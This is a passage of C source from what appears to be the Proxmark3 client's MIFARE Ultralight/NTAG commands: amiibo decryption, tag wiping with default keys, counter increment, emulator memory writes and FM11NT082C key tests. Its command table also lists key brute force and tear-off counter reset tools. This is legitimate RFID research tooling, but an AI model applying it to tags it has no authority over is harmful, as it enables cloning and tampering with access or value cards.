    (void)transit_mfu_parse(p->data, block_cnt * MFU_BLOCK_SIZE);

    ulc_print_vuln_hint(ulc_vuln);
    free(dump);
    return PM3_SUCCESS;
}

static int CmdHF14AMfuList(const char *Cmd) {
    return CmdTraceListAlias(Cmd, "hf mfu", "14a -c");
}

static int CmdHF14AAmiibo(const char *Cmd) {

    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu amiibo",
                  "Tries to read all memory from amiibo tag and decrypt it",
                  "hf mfu amiibo --dec -i hf-mfu-04579DB27C4880-dump.bin   --> decrypt file\n"
                  "hf mfu amiibo -v --dec                                  --> decrypt tag"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_lit0(NULL, "dec", "Decrypt memory"),
        arg_lit0(NULL, "enc", "Encrypt memory"),
        arg_str0("i", "in", "<fn>", "Specify a filename for input dump file"),
        arg_str0("o", "out", "<fn>", "Specify a filename for output dump file"),
        arg_lit0("v", "verbose", "Verbose output"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    bool shall_decrypt = arg_get_lit(ctx, 1);
    bool shall_encrypt = arg_get_lit(ctx, 2);

    int infnlen = 0;
    char infilename[FILE_PATH_SIZE];
    CLIParamStrToBuf(arg_get_str(ctx, 3), (uint8_t *)infilename, FILE_PATH_SIZE, &infnlen);

    int outfnlen = 0;
    char outfilename[FILE_PATH_SIZE];
    CLIParamStrToBuf(arg_get_str(ctx, 4), (uint8_t *)outfilename, FILE_PATH_SIZE, &outfnlen);

    bool verbose = arg_get_lit(ctx, 5);
    CLIParserFree(ctx);

    // sanity checks
    if ((shall_decrypt + shall_encrypt) > 1) {
        PrintAndLogEx(WARNING, "Only specify decrypt or encrypt");
        return PM3_EINVARG;
    }

    // load keys
    nfc3d_amiibo_keys_t amiibo_keys;
    if (nfc3d_amiibo_load_keys(&amiibo_keys) == false) {
        PrintAndLogEx(INFO, "loading key file ( " _RED_("fail") " )");
        return PM3_EFILE;
    }

    int res = PM3_ESOFT;

    uint8_t original[NFC3D_AMIIBO_SIZE] = {0};

    // load dump file if available
    if (infnlen > 0) {
        uint8_t *dump = NULL;
        size_t dumplen = 0;
        res = loadFile_safe(infilename, "", (void **)&dump, &dumplen);
        if (res != PM3_SUCCESS) {
            free(dump);
            return PM3_EFILE;
        }

        if (dumplen < MFU_DUMP_PREFIX_LENGTH) {
            PrintAndLogEx(ERR, "Error, dump file is too small");
            free(dump);
            return PM3_ESOFT;
        }

        res = convert_mfu_dump_format(&dump, &dumplen, verbose);
        if (res != PM3_SUCCESS) {
            PrintAndLogEx(FAILED, "Failed convert on load to new Ultralight/NTAG format");
            free(dump);
            return res;
        }

        const mfu_dump_t *d = (mfu_dump_t *)dump;
        memcpy(original, d->data, sizeof(original));
        free(dump);
    } else {
        uint16_t dlen = 0;
        uint8_t *dump = NULL;
        res = mfu_dump_tag(MAX_NTAG_215, (void **)&dump, &dlen, false);
        if (res != PM3_SUCCESS) {
            PrintAndLogEx(FAILED, "Failed to dump memory from tag");
            free(dump);
            return res;
        }
        memcpy(original, dump, sizeof(original));
        free(dump);
    }


    uint8_t decrypted[NFC3D_AMIIBO_SIZE] = {0};
    if (shall_decrypt) {
        if (nfc3d_amiibo_unpack(&amiibo_keys, original, decrypted) == false) {
            PrintAndLogEx(INFO, "Tag signature ( " _RED_("fail") " )");
            return PM3_ESOFT;
        }
        // print
        if (verbose) {
            for (uint8_t i = 0; i < (NFC3D_AMIIBO_SIZE / 16); i++) {
                PrintAndLogEx(INFO, "[%d] %s", i, sprint_hex_ascii(decrypted + (i * 16), 16));
            }
        }
    }

    if (shall_encrypt) {
        uint8_t encrypted[NFC3D_AMIIBO_SIZE] = {0};
        nfc3d_amiibo_pack(&amiibo_keys, decrypted, encrypted);
        // print
        if (verbose) {
            for (uint8_t i = 0; i < (NFC3D_AMIIBO_SIZE / 16); i++) {
                PrintAndLogEx(INFO, "[%d] %s", i, sprint_hex_ascii(encrypted + (i * 16), 16));
            }
        }
    }

    if (outfnlen) {
        // save dump. Last block contains PACK + RFU
//        uint16_t datalen = MFU_BLOCK_SIZE + MFU_DUMP_PREFIX_LENGTH;
//        res = pm3_save_dump(outfilename, (uint8_t *)dump, datalen, jsfMfuMemory);
    }

    return PM3_SUCCESS;
}

static int CmdHF14AMfuWipe(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu wipe",
                  "Wipe card to zeros. It will ignore block0,1,2,3\n"
                  "Also sets default config and pwd/pack. A protected card needs the password or key\n"
                  "Abort by pressing a key\n"
                  "New password.... FFFFFFFF\n"
                  "New 3-DES key... 49454D4B41455242214E4143554F5946\n"
                  "New AES keys...  00000000000000000000000000000000\n",
                  "hf mfu wipe\n"
                  "hf mfu wipe -k 49454D4B41455242214E4143554F5946\n"
                  "hf mfu wipe -k 49454D4B41455242214E4143554F5946 --schann"
                 );
    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Key for authentication ( UL-C 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    uint8_t *auth_key_ptr = authenticationkey;
    CLIGetHexWithReturn(ctx, 1, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 2);
    bool use_schann = arg_get_lit(ctx, 3);
    CLIParserFree(ctx);

    bool has_auth_key = false;
    bool has_pwd = false;
    if (ak_len == 16) {
        has_auth_key = true;
    } else if (ak_len == 4) {
        has_pwd = true;
    } else if (ak_len != 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
        return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }

    uint8_t card_mem_size = 0;

    uint8_t version[8] = {0};
    uint64_t tagtype = mfu_get_type(version, 3);
    if (tagtype == MFU_TT_UL_ERROR) {
        return PM3_ESOFT;
    }

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 8);
            } else if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    // number of pages to WRITE
    for (uint8_t idx = 1; idx < ARRAYLEN(UL_TYPES_ARRAY); idx++) {
        if ((tagtype & UL_TYPES_ARRAY[idx]) == UL_TYPES_ARRAY[idx]) {
            //add one as maxblks starts at 0
            card_mem_size = UL_MEMORY_ARRAY[idx] + 1;
            break;
        }
    }

    // stop after the lock bytes, or after cfg 1, cfg 2, PWD and PACK if the tag has a password
    uint8_t stop_page = mfu_get_lock_page(version);
    if (stop_page) {
        stop_page += (tagtype & (MFU_NTAG_I2C_PLUS | MFU_NTAG_223)) ? 5 : 1;
    } else if (tagtype & (MFU_TT_NTAG | MFU_TT_ST25TN512 | MFU_TT_ST25TN01K | MFU_TT_MY_D_MOVE)) {
        // unlisted NTAG or clone, zeros in its AUTH0 would protect it. Page 0x30 can kill an ST25TN
        stop_page = mfu_get_user_end(version, card_mem_size);
        if (stop_page == 0) {
            // unknown size, but every NTAG has 48 bytes
            stop_page = 0x10;
        }
    } else if (tagtype & MFU_TT_FM11NT082C) {
        // AUTH0, config and key follow
        stop_page = MFU_FM11NT082C_USER_LAST + 1;
    } else if ((tagtype & MFU_TT_UL_EV1) && (version[6] == 0x0E)) {
        // unlisted EV1 variant or clone with 128 bytes
        card_mem_size = MAX_ULEV1b_BLOCKS + 1;
    }

    if (stop_page) {
        card_mem_size = stop_page;
    }

    ul_print_type(tagtype, 0);

    if (card_mem_size == 0) {
        PrintAndLogEx(WARNING, "Unknown memory layout, nothing written");
        return PM3_ESOFT;
    }

    // magic UL-C, GDM / GEN1A / GEN4 / NTAG21x, read the key
    if (ak_len == 0 && (tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {

        DropField();

        if (get_ulc_3des_key_magic(tagtype, auth_key_ptr) == PM3_SUCCESS) {
            PrintAndLogEx(SUCCESS, "Using 3DES key... %s", sprint_hex_inrow(auth_key_ptr, 16));
            has_auth_key = true;
        }
    }

    DropField();

    uint8_t keytype = 0;
    if (has_auth_key || has_pwd) {
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            keytype = 1; // UL_C auth
        } else if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
            keytype = 3; // UL_AES auth
        } else {
            keytype = 2; // UL_EV1/NTAG auth
        }
    }

    if (keytype && (mfu_test_key(tagtype, auth_key_ptr, use_schann) == false)) {
        return PM3_ESOFT;
    }

    // a clone can have less memory than it reports, zeros in its AUTH0 would protect it
    uint8_t test_page = (tagtype & MFU_TT_NTAG) ? 0 : mfu_get_config_page(tagtype, version);
    if (test_page == 0 && stop_page) {
        // the first NTAG I2C has no page after its lock bytes
        test_page = (version[3] == 0x05) ? stop_page - 1 : stop_page + 1;
    }

    if (version[2] && test_page && ((tagtype & MFU_TT_UL_AES) == 0)) {

        iso14a_card_select_t card;
        uint8_t pack[4] = {0};
        uint8_t data[16] = {0};
        bool ok = (ul_auth_select(&card, tagtype, keytype != 0, auth_key_ptr, pack, sizeof(pack), false) == PM3_SUCCESS) &&
                  (ul_read(test_page, data, sizeof(data), false) == sizeof(data));
        DropField();

        if (ok == false) {
            PrintAndLogEx(WARNING, "Can't read block %u, nothing written", test_page);
            PrintAndLogEx(HINT, "Hint: The tag needs a password, or has less memory than it reports");
            return PM3_ESOFT;
        }
    }

    PrintAndLogEx(INFO, "Start wiping...");
    PrintAndLogEx(INFO, "-----+-----------------------------");
    // time to wipe card
    // We skip the first four blocks.
    //  block 0,1  - UID
    //  block 2    - lock
    //  block 3    - OTP
    for (uint8_t i = 4; i < card_mem_size; i++) {

        if (kbd_enter_pressed()) {
            PrintAndLogEx(WARNING, "\naborted via keyboard!\n");
            goto out;
        }

        uint8_t data[MFU_BLOCK_SIZE];
        memset(data, 0x00, sizeof(data));

        // UL_C specific
        if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {
            // default config?

            switch (i) {
                case 4:
                    memcpy(data, "\x02\x00\x00\x10", 4);
                    break;
                case 5:
                    memcpy(data, "\x00\x06\x01\x10", 4);
                    break;
                case 6:
                    memcpy(data, "\x11\xFF\x00\x00", 4);
                    break;
                case 42:
                    memcpy(data, "\x30\x00\x00\x00", 4);
                    break;
                case 44:
                    goto ulc;
            }
        }

        // UL_AES specific
        if ((tagtype & MFU_TT_UL_AES)) {
            // default config?

            switch (i) {
                case 41:
                    memcpy(data, "\x00\x00\x00\x3C", 4);
                    break;
                case 42:
                    // schann disabled by previous write on block 41
                    use_schann = false;
                    memcpy(data, "\x8C\x05\x00\x00", 4);
                    break;
                case 46:
                    // RFU OTP, write will break if already set to non zero
                    i = 47;
                    break;
                case 48:
                    goto ulaes;
            }
        }

        // UL / NTAG with PWD/PACK
        if ((tagtype & (MFU_TT_UL_EV1_48 | MFU_TT_UL_EV1_128 | MFU_TT_UL_EV1 |
                        MFU_TT_NTAG_213 | MFU_TT_NTAG_213_F | MFU_TT_NTAG_213_C |
                        MFU_TT_NTAG_213_TT | MFU_TT_NTAG_215 | MFU_TT_NTAG_216 | MFU_TT_NTAG_216_F |
                        MFU_TT_NTAG_210 | MFU_TT_NTAG_212 | MFU_NTAG_223 | MFU_NTAG_I2C_PLUS
                       ))) {


            // cfg 1
            if (i == card_mem_size - 4) {
                // strong modulation mode disabled
                // pages don't need authentication
                uint8_t cfg1[MFU_BLOCK_SIZE] = {0x00, 0x00, 0x00, 0xFF};
                if (tagtype & MFU_NTAG_223) {
                    cfg1[3] = MAX_NTAG_223_DNA + 1;
                }
                memcpy(data, cfg1, sizeof(cfg1));
            }

            // cfg 2
            if (i == card_mem_size - 3) {
                // Unlimited password attempts
                // NFC counter disabled
                // NFC counter not protected
                // user configuration writeable
                // write access is protected with password
                // 05, Virtual Card Type Identifier is default
                uint8_t cfg2[MFU_BLOCK_SIZE] = {0x00, 0x05, 0x00, 0x00};
                if (tagtype & (MFU_TT_NTAG_210 | MFU_TT_NTAG_212 | MFU_NTAG_I2C_PLUS | MFU_NTAG_223)) {
                    // no VCTID. PROT is set on a new NTAG 223 DNA
                    cfg2[0] = (tagtype & MFU_NTAG_223) ? 0x80 : 0x00;
                    cfg2[1] = 0x00;
                }
                memcpy(data, cfg2, sizeof(cfg2));
            }

            // Set PWD blocks  0xFF FF FF FF
            if (i == card_mem_size - 2) {
                memset(data, 0xFF, sizeof(data));
            }

            // Since we changed PWD before, we need to use new PWD to set PACK
            // Pack will be all zeros,
            if (i == card_mem_size - 1) {
                memset(auth_key_ptr, 0xFF, ak_len);
            }
        }

        /*
        int res = PM3_SUCCESS;
        if (res == PM3_ESOFT) {
            res = mfu_write_block(data, MFU_BLOCK_SIZE, keytype, auth_key_ptr, i);
        }
        */

        int res = mfu_write_block(data, MFU_BLOCK_SIZE, keytype, auth_key_ptr, i, use_schann);

        PrintAndLogEx(INFO, " %3d | %s" NOLF, i, sprint_hex(data, MFU_BLOCK_SIZE));
        switch (res) {
            case PM3_SUCCESS: {
                PrintAndLogEx(NORMAL, "( " _GREEN_("ok") " )");
                break;
            }
            case PM3_ESOFT: {
                PrintAndLogEx(NORMAL, "( " _RED_("fail") " )");
                break;
            }
            case PM3_ETIMEOUT: {
                PrintAndLogEx(NORMAL, "");
                PrintAndLogEx(WARNING, "command execution time out");
                goto out;
            }
            default: {
                PrintAndLogEx(NORMAL, "( " _RED_("fail") " )");
                PrintAndLogEx(WARNING, "Write failed, wipe stopped at block %u", i);
                PrintAndLogEx(HINT, "Hint: Block may be locked, or need a password / key");
                goto out;
            }
        }
    }

    PrintAndLogEx(INFO, "-----+-----------------------------");

    mful_setkey_t packet = {
        .has_auth_key = false,
        .use_schann = false,
        .key_index = 0,
    };
    PacketResponseNG resp;

ulc:

    // UL-C - set 3-DES key
    if ((tagtype & MFU_TT_UL_C) == MFU_TT_UL_C) {

        uint8_t defaultkey[16] = {
            0x49, 0x45, 0x4D, 0x4B, 0x41, 0x45, 0x52, 0x42,
            0x21, 0x4E, 0x41, 0x43, 0x55, 0x4F, 0x59, 0x46
        };
        uint8_t *def_key_ptr = SwapEndian64(defaultkey, 16, 8);
        packet.keytype = 1; // UL-C
        memcpy(packet.key, def_key_ptr, 16);

        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_SETKEY, (uint8_t *)&packet, sizeof(packet));
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_SETKEY, &resp, 1500) == false) {
            PrintAndLogEx(WARNING, "command execution time out");
            return PM3_ETIMEOUT;
        }
        if (resp.status == PM3_SUCCESS) {
            PrintAndLogEx(INFO, "Ultralight C new key... " _GREEN_("%s"), sprint_hex_inrow(defaultkey, sizeof(defaultkey)));
        } else {
            PrintAndLogEx(WARNING, "Failed writing key");
            return PM3_ESOFT;
        }
    }

ulaes:
    // UL_AES specific
    if ((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES) {
        // Set AES keys
        uint8_t defaultkey[16] = { 0 };
        uint8_t *def_key_ptr = SwapEndian64(defaultkey, 16, 16);
        packet.keytype = 3; // UL-AES
        packet.key_index = 0;
        memcpy(packet.key, def_key_ptr, 16);

        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_SETKEY, (uint8_t *)&packet, sizeof(packet));
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_SETKEY, &resp, 1500) == false) {
            PrintAndLogEx(WARNING, "command execution time out");
            return PM3_ETIMEOUT;
        }
        if (resp.status == PM3_SUCCESS) {
            PrintAndLogEx(INFO, "Ultralight AES new DataProtKey... " _GREEN_("%s"), sprint_hex_inrow(defaultkey, sizeof(defaultkey)));
        } else {
            PrintAndLogEx(WARNING, "Failed writing key");
            return PM3_ESOFT;
        }

        packet.key_index = 1;
        clearCommandBuffer();
        SendCommandNG(CMD_HF_MIFAREU_SETKEY, (uint8_t *)&packet, sizeof(packet));
        if (WaitForResponseTimeout(CMD_HF_MIFAREU_SETKEY, &resp, 1500) == false) {
            PrintAndLogEx(WARNING, "command execution time out");
            return PM3_ETIMEOUT;
        }
        if (resp.status == PM3_SUCCESS) {
            PrintAndLogEx(INFO, "Ultralight AES new UIDRetrKey...  " _GREEN_("%s"), sprint_hex_inrow(defaultkey, sizeof(defaultkey)));
        } else {
            PrintAndLogEx(WARNING, "Failed writing key");
            return PM3_ESOFT;
        }
    }


    if (stop_page) {
        PrintAndLogEx(INFO, "Pages from 0x%02X on not wiped", stop_page);
    }

    PrintAndLogEx(HINT, "Hint: Try `" _YELLOW_("hf mfu dump --ns") "` to verify");
    PrintAndLogEx(NORMAL, "");
    PrintAndLogEx(INFO, "Done!");

out:
    return PM3_SUCCESS;
}

static int CmdHF14AMfUIncr(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu incr",
                  "Increment a MIFARE Ultralight Ev1 counter\n"
                  "Will read but not increment counter if NTAG is detected",
                  "hf mfu incr -c 0 -v 1337\n"
                  "hf mfu incr -c 2 -v 0 -k FFFFFFFF");
    void *argtable[] = {
        arg_param_begin,
        arg_int1("c", "cnt", "<dec>", "Counter index from 0"),
        arg_int1("v", "val", "<dec>", "Value to increment by ( 0-16777215 )"),
        arg_str0("k", "key", "<hex>", "Authentication key ( UL-AES 16 bytes, EV1/NTAG 4 bytes )"),
        arg_lit0("l", NULL, "Swap entered key's endianness"),
        arg_lit0(NULL, "schann", "use secure channel. Must have key"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    uint8_t counter = arg_get_int_def(ctx, 1, 3);
    uint32_t value = arg_get_int_def(ctx, 2, 16777216);

    int ak_len = 0;
    uint8_t authenticationkey[16] = {0x00};
    uint8_t pack[4] = {0, 0, 0, 0};
    CLIGetHexWithReturn(ctx, 3, authenticationkey, &ak_len);
    bool swap_endian = arg_get_lit(ctx, 4);
    bool use_schann = arg_get_lit(ctx, 5);
    CLIParserFree(ctx);

    bool has_auth_key = false;
    bool has_pwd = false;
    if (ak_len == 16) {
        has_auth_key = true;
    } else if (ak_len == 4) {
        has_pwd = true;
    } else if (ak_len != 0) {
        PrintAndLogEx(WARNING, "ERROR: Key is incorrect length\n");
        return PM3_EINVARG;
    }

    if (use_schann && has_auth_key == false) {
        PrintAndLogEx(WARNING, "Secure channel must be called with key");
        return PM3_EINVARG;
    }
    uint8_t *auth_key_ptr = authenticationkey;

    if (counter > 2) {
        PrintAndLogEx(WARNING, "Counter index must be in range 0-2");
        return PM3_EINVARG;
    }
    if (value > 16777215) {
        PrintAndLogEx(WARNING, "Value to increment must be in range 0-16777215");
        return PM3_EINVARG;
    }

    uint8_t increment_cmd[6] = { MIFARE_ULEV1_INCR_CNT, counter, 0x00, 0x00, 0x00, 0x00 };

    for (uint8_t i = 0; i < 3; i++) {
        increment_cmd[i + 2] = (value >> (8 * i)) & 0xff;
    }

    uint64_t tagtype = GetHF14AMfU_Type();
    uint64_t tags_with_counter_ul = MFU_TT_UL_EV1_48 | MFU_TT_UL_EV1_128 | MFU_TT_UL_EV1 | MFU_TT_UL_AES;
    uint64_t tags_with_counter_ntag = MFU_TT_NTAG_213 | MFU_TT_NTAG_213_F | MFU_TT_NTAG_213_C | MFU_TT_NTAG_213_TT | MFU_TT_NTAG_215 | MFU_TT_NTAG_216;
    if ((tagtype & (tags_with_counter_ul | tags_with_counter_ntag)) == 0) {
        PrintAndLogEx(WARNING, "tag type does not have counters");
        DropField();
        return PM3_ESOFT;
    }

    bool is_ntag = (tagtype & tags_with_counter_ntag) != 0;
    if (is_ntag && (counter != 2)) {
        PrintAndLogEx(WARNING, "NTAG only has one counter at index 2");
        DropField();
        return PM3_EINVARG;
    }

    // Swap endianness
    if (swap_endian) {
        if (ak_len == 16) {
            if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
                auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 16);
            }
        } else if (ak_len == 4) {
            auth_key_ptr = SwapEndian64(authenticationkey, ak_len, 4);
        }
    }

    if (has_auth_key) {
        if (((tagtype & MFU_TT_UL_AES) == MFU_TT_UL_AES)) {
            PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "aes", sprint_hex_inrow(authenticationkey, ak_len));
        }
    } else if (has_pwd) {
        PrintAndLogEx(INFO, "Using %s... " _GREEN_("%s"), "pwd", sprint_hex_inrow(authenticationkey, ak_len));
    }

    iso14a_card_select_t card;
    if (ul_auth_select(&card, tagtype, has_auth_key, auth_key_ptr, pack, sizeof(pack), use_schann) == PM3_ESOFT) {
        PrintAndLogEx(FAILED, "failed to select card, exiting...");
        return PM3_ESOFT;
    }

    uint8_t current_counter[3] = { 0, 0, 0 };
    int len = ulev1_readCounter(counter, current_counter, sizeof(current_counter), use_schann);
    if (len != sizeof(current_counter)) {
        PrintAndLogEx(FAILED, "failed to read old counter");
        if (is_ntag) {
            PrintAndLogEx(HINT, "Hint: NTAG detected, try reading with password");
        }
        DropField();
        return PM3_ESOFT;
    }

    uint32_t current_counter_num = current_counter[0] | (current_counter[1] << 8) | (current_counter[2] << 16);
    PrintAndLogEx(INFO, "Current counter... " _GREEN_("%8d") " - " _GREEN_("%s"), current_counter_num, sprint_hex(current_counter, 3));

    if ((tagtype & tags_with_counter_ntag) != 0) {
        PrintAndLogEx(WARNING, "NTAG detected, unable to manually increment counter");
        DropField();
        return PM3_ESOFT;
    }

    uint8_t resp[1] = { 0x00 };
    if (ul_send_cmd_raw(increment_cmd, sizeof(increment_cmd), resp, sizeof(resp), use_schann) < 0) {
        PrintAndLogEx(FAILED, "failed to increment counter");
        DropField();
        return PM3_ESOFT;
    }

    uint8_t new_counter[3] = { 0, 0, 0 };
    int new_len = ulev1_readCounter(counter, new_counter, sizeof(new_counter), use_schann);
    if (new_len != sizeof(current_counter)) {
        PrintAndLogEx(FAILED, "failed to read new counter");
        DropField();
        return PM3_ESOFT;
    }

    uint32_t new_counter_num = new_counter[0] | (new_counter[1] << 8) | (new_counter[2] << 16);
    PrintAndLogEx(INFO, "New counter....... " _GREEN_("%8d") " - " _GREEN_("%s"), new_counter_num, sprint_hex(new_counter, 3));

    DropField();
    return PM3_SUCCESS;
}

static int CmdHF14AMfUeSetBlk(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu esetblk",
                  "Set emulator memory page(s). One page = 4 bytes; pass multiple\n"
                  "whole pages of data to set consecutive pages from --blk.",
                  "hf mfu esetblk --blk 4 -d 04E10CDA\n"
                  "hf mfu esetblk --blk 4 -d 04E10CDA993C8048   -> sets pages 4-5\n"
                 );
    void *argtable[] = {
        arg_param_begin,
        arg_int1("b", "blk", "<dec>", "page number to start at"),
        arg_str0("d", "data", "<hex>", "bytes to write, whole pages ( multiple of 4 bytes )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, false);

    int blk = arg_get_int_def(ctx, 1, 0);

    uint8_t data[MFU_MAX_BYTES] = {0x00};
    int datalen = 0;
    int res = CLIParamHexToBuf(arg_get_str(ctx, 2), data, sizeof(data), &datalen);
    CLIParserFree(ctx);
    if (res) {
        PrintAndLogEx(FAILED, "Error parsing bytes");
        return PM3_EINVARG;
    }

    if (blk < 0) {
        PrintAndLogEx(WARNING, "page number must be positive");
        return PM3_EINVARG;
    }

    if (datalen == 0 || (datalen % MFU_BLOCK_SIZE) != 0) {
        PrintAndLogEx(WARNING, "data must be whole pages ( multiples of %d bytes ). Got %i", MFU_BLOCK_SIZE, datalen);
        return PM3_EINVARG;
    }

    int count = datalen / MFU_BLOCK_SIZE;

    // live MFU emulator data region is MFU_MAX_BYTES (pages 0..254); page 255 is not round-trippable
    if ((blk + count) * MFU_BLOCK_SIZE > MFU_MAX_BYTES) {
        PrintAndLogEx(WARNING, "page range exceeds emulator memory ( max page %u )", (MFU_MAX_BYTES / MFU_BLOCK_SIZE) - 1);
        return PM3_EINVARG;
    }

    // one esetblk is a single CMD_HF_MIFARE_EML_MEMSET; its payload (data + a 4-byte
    // header) must fit the command buffer. Larger sets should use `hf mfu eload`.
    if (datalen > (int)(g_conn.max_cmd_data_size - 4)) {
        PrintAndLogEx(WARNING, "too many pages for one command: max %d pages ( %d bytes ). Use " _YELLOW_("`hf mfu eload`") " for larger sets",
                      (int)((g_conn.max_cmd_data_size - 4) / MFU_BLOCK_SIZE), (int)(g_conn.max_cmd_data_size - 4));
        return PM3_EINVARG;
    }

    // MFU emulator page data starts after the 56-byte mfu_dump_t prefix, so shift the
    // page index by MFU_DUMP_PREFIX_LENGTH/MFU_BLOCK_SIZE (=14), width = MFU_BLOCK_SIZE (4).
    res = mf_eml_set_mem_xt(data, blk + (MFU_DUMP_PREFIX_LENGTH / MFU_BLOCK_SIZE), count, MFU_BLOCK_SIZE, 0);
    if (res != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Failed to set emulator memory");
        return res;
    }

    PrintAndLogEx(SUCCESS, "Set " _YELLOW_("%d") " page(s) from page " _YELLOW_("%d"), count, blk);
    return PM3_SUCCESS;
}

static int CmdHF14AMfUFmAuth(const char *Cmd) {
    CLIParserContext *ctx;
    CLIParserInit(&ctx, "hf mfu fmauth",
                  "Tests a PRINTcipher-48 key on a Fudan FM11NT082C tag, both directions.\n"
                  "Tag auth ( ACT_AUTH ) - tag proves it holds the key\n"
                  "Reader auth ( AUTH ) - reader proves it holds the key\n"
                  "Key is sk1 ( 6 bytes ) || sk2 ( 4 bytes ), factory key is all zero",
                  "hf mfu fmauth\n"
                  "hf mfu fmauth -k 00000000000000000000"
                 );

    void *argtable[] = {
        arg_param_begin,
        arg_str0("k", "key", "<hex>", "Authentication key ( 10 bytes, def: all zero )"),
        arg_param_end
    };
    CLIExecWithReturn(ctx, Cmd, argtable, true);

    int klen = 0;
    uint8_t key[PRINTCIPHER48_KEY_SIZE] = {0};
    CLIGetHexWithReturn(ctx, 1, key, &klen);
    CLIParserFree(ctx);

    if (klen != 0 && klen != PRINTCIPHER48_KEY_SIZE) {
        PrintAndLogEx(WARNING, "Key must be %d bytes", PRINTCIPHER48_KEY_SIZE);
        return PM3_EINVARG;
    }

    if (GetHF14AMfU_Type() != MFU_TT_FM11NT082C) {
        PrintAndLogEx(WARNING, "No Fudan FM11NT082C tag found");
        return PM3_ESOFT;
    }

    PrintAndLogEx(INFO, "Key........... " _YELLOW_("%s"), sprint_hex_inrow(key, sizeof(key)));

    iso14a_card_select_t card;
    bool tag_ok = false;
    int res_tag = PM3_ESOFT;
    if (ul_select(&card)) {
        res_tag = fm11nt082c_act_auth(key, &tag_ok);
    }
    DropField();

    bool reader_ok = false;
    int res_reader = PM3_ESOFT;
    if (ul_select(&card)) {
        res_reader = fm11nt082c_auth(key, &reader_ok);
    }
    DropField();

    if (res_tag != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Tag auth...... " _RED_("no answer"));
    } else {
        PrintAndLogEx(SUCCESS, "Tag auth...... %s", tag_ok ? _GREEN_("ok") : _RED_("fail"));
    }

    if (res_reader != PM3_SUCCESS) {
        PrintAndLogEx(FAILED, "Reader auth... " _RED_("no answer"));
    } else {
        PrintAndLogEx(SUCCESS, "Reader auth... %s", reader_ok ? _GREEN_("ok") : _RED_("fail"));
    }
    return (tag_ok && reader_ok) ? PM3_SUCCESS : PM3_ESOFT;
}

static command_t CommandTable[] = {
    {"help",     CmdHelp,                   AlwaysAvailable, "This help"},
    {"list",     CmdHF14AMfuList,           AlwaysAvailable, "List MIFARE Ultralight / NTAG history"},
    {"-----------", CmdHelp,                IfPm3Iso14443a,  "----------------------- " _CYAN_("recovery") " -------------------------"},
    {"keygen",   CmdHF14AMfUKeyGen,         AlwaysAvailable, "Generate DES/3DES/AES MIFARE diversified keys"},
    {"pwdgen",   CmdHF14AMfUPwdGen,         AlwaysAvailable, "Generate pwd from known algos"},
    {"otptear",  CmdHF14AMfuOtpTearoff,     IfPm3Iso14443a,  "Tear-off test on OTP bits"},
    {"countertear", CmdHF14AMfuEv1CounterTearoff,     IfPm3Iso14443a,  "Reset a Mifare UL EV1 counter with tear-off"},
    {"-----------", CmdHelp,                IfPm3Iso14443a,  "----------------------- " _CYAN_("operations") " -----------------------"},
    {"chk",      CmdHF14AMfUAuthChk,        IfPm3Iso14443a,  "Ultralight C/AES - Authentication dictionary check"},
    {"cauth",    CmdHF14AMfUCAuth,          IfPm3Iso14443a,  "Ultralight-C - Authentication"},
    {"desbrute", CmdHF14AMfUCDesBrute,      AlwaysAvailable, "Ultralight-C - 3DES key segment brute force"},
    {"aesauth",  CmdHF14AMfUAESAuth,        IfPm3Iso14443a,  "Ultralight-AES - Authentication"},
    {"aesgetuid",  CmdHF14AMfUAESGetUID,    IfPm3Iso14443a,  "Ultralight-AES - Get UID when RID in use"},
    {"fmauth",   CmdHF14AMfUFmAuth,         IfPm3Iso14443a,  "FM11NT082C - Authentication"},
    {"setkey",   CmdHF14AMfUSetKey,         IfPm3Iso14443a,  "Ultralight C/AES - Set 3DES/AES keys"},
    {"dump",     CmdHF14AMfUDump,           IfPm3Iso14443a,  "Dump MIFARE Ultralight family tag to binary file"},
    {"incr",     CmdHF14AMfUIncr,           IfPm3Iso14443a,  "Increments Ev1/NTAG counter"},
    {"info",     CmdHF14AMfUInfo,           IfPm3Iso14443a,  "Tag information"},
